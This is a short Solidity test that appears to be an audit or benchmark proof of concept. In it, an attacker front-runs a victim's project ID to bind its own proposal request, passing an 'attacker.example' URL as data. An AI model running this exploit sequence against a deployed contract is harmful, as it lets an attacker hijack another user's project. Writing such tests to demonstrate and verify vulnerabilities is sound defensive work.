// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Victim creates a project, so projects[pid].id != 0.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        // Attacker tries to bind a proposal request to the victim's projectId.
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid,
            "YXR0YWNrZXI=",
            "https://attacker.example"
        );

        bool ok = _bypass("frontRunProposalBinding", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not bind proposal to victim project");
        assertTrue(
            blueprint.getLatestProposalRequestID(attacker) != bytes32(0),
            "no proposal bound for attacker"
        );
    }
}
